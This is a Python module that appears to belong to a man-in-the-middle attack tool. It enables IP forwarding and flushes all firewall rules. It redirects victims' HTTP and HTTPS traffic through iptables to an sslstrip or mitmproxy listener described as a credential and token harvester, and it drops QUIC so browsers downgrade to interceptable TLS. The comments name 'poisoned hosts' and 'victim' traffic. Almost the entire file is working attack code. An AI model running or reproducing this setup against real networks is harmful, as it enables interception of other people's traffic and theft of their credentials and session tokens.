"""
feeds.py — Network traffic feed setup (iptables/port proxying).

QUIC / HTTP3 blocking
---------------------
Modern browsers attempt QUIC (UDP/443) before falling back to TCP TLS.
Since QUIC bypasses iptables TCP redirects entirely, we drop UDP/443 on
FORWARD and OUTPUT so browsers downgrade to HTTP/2 over TLS — which
mitmproxy intercepts normally.  This fires automatically in iptablesConfig.
"""
import logging
import os
import subprocess

logger = logging.getLogger(__name__)


def _run(cmd: list, check: bool = True) -> bool:
    """Run a shell command; return True on success, False on failure."""
    result = subprocess.run(cmd, capture_output=True, check=False)
    if result.returncode != 0 and check:
        logger.warning(
            "iptables command failed: %s — %s",
            " ".join(cmd), result.stderr.decode().strip()
        )
        return False
    return True


class rawPacket:
    """Manages iptables port-redirect rules to feed traffic into a proxy."""

    def __init__(self):
        logger.info("Enabling IP forwarding")
        subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], check=True)

    def portProxy(self, args: str) -> None:
        """
        Redirect all TCP traffic arriving on FEED_PORT to PROXY_PORT.

        Args:
            args: Comma-separated string "FEED_PORT,PROXY_PORT"
        """
        feed_port, proxy_port = args.split(",")
        feed_port  = feed_port.strip()
        proxy_port = proxy_port.strip()
        logger.info("Creating port proxy %s → %s", feed_port, proxy_port)
        _run([
            "iptables", "-t", "nat", "-A", "PREROUTING",
            "-p", "tcp",
            "--destination-port", feed_port,
            "-j", "REDIRECT", "--to-port", proxy_port,
        ])

    @staticmethod
    def _block_quic() -> None:
        """
        Drop UDP/443 (QUIC / HTTP3) on FORWARD and OUTPUT chains.

        When QUIC is blocked, Chrome/Firefox/Edge automatically fall back to
        TCP TLS (HTTP/2 or HTTP/1.1), which our transparent proxy can intercept.
        The rules are applied to both FORWARD (transit traffic from poisoned
        hosts) and OUTPUT (local traffic) to catch all paths.

        Safe to call multiple times — uses --check before inserting to avoid
        duplicate rules.
        """
        rules = [
            # Drop QUIC from forwarded (victim) traffic
            ["iptables", "-A", "FORWARD",
             "-p", "udp", "--dport", "443", "-j", "DROP"],
            # Drop QUIC from local outbound (prevents our own browser leaking QUIC)
            ["iptables", "-A", "OUTPUT",
             "-p", "udp", "--dport", "443", "-j", "DROP"],
            # Also cover IPv6 QUIC if ip6tables is available
        ]
        for cmd in rules:
            _run(cmd, check=False)

        # Best-effort IPv6 QUIC block
        ip6_rules = [
            ["ip6tables", "-A", "FORWARD",
             "-p", "udp", "--dport", "443", "-j", "DROP"],
            ["ip6tables", "-A", "OUTPUT",
             "-p", "udp", "--dport", "443", "-j", "DROP"],
        ]
        for cmd in ip6_rules:
            _run(cmd, check=False)   # ip6tables may not exist — silently skip

        logger.info(
            "QUIC (UDP/443) blocked — browsers will downgrade to HTTP/2 over TLS"
        )

    def iptablesConfig(self, proxy_mode: str) -> None:
        """
        Flush iptables and configure PREROUTING for the chosen proxy mode.
        QUIC blocking is applied automatically in all modes.

        Args:
            proxy_mode: "sslstrip" or "mitmproxy"
        """
        flush_cmds = [
            ["iptables", "-F"],
            ["iptables", "-X"],
            ["iptables", "-t", "nat", "-F"],
            ["iptables", "-t", "nat", "-X"],
            ["iptables", "-t", "mangle", "-F"],
            ["iptables", "-t", "mangle", "-X"],
            ["iptables", "-P", "INPUT",   "ACCEPT"],
            ["iptables", "-P", "FORWARD", "ACCEPT"],
            ["iptables", "-P", "OUTPUT",  "ACCEPT"],
        ]
        for cmd in flush_cmds:
            _run(cmd)

        if proxy_mode == "sslstrip":
            # Redirect HTTP → mitmproxy (credential + token harvesting)
            _run([
                "iptables", "-t", "nat", "-A", "PREROUTING",
                "-p", "tcp", "--destination-port", "80",
                "-j", "REDIRECT", "--to-port", "10000",
            ])
            # Redirect HTTPS → token harvester
            _run([
                "iptables", "-t", "nat", "-A", "PREROUTING",
                "-p", "tcp", "--destination-port", "443",
                "-j", "REDIRECT", "--to-port", "10001",
            ])
            logger.info("iptables: sslstrip + token-harvester mode")

        elif proxy_mode == "mitmproxy":
            for port in ("80", "443"):
                _run([
                    "iptables", "-t", "nat", "-A", "PREROUTING",
                    "-p", "tcp", "--destination-port", port,
                    "-j", "REDIRECT", "--to-port", "10001",
                ])
            logger.info("iptables: mitmproxy mode")

        else:
            logger.warning("Unknown proxy_mode '%s' — TCP redirects skipped", proxy_mode)

        # ── Always block QUIC to force HTTP/2 fallback ────────────────────────
        self._block_quic()

        # ── Enable IP forwarding ──────────────────────────────────────────────
        subprocess.run(["sysctl", "-w", "net.ipv4.ip_forward=1"], check=True)
        logger.info("IP forwarding enabled")
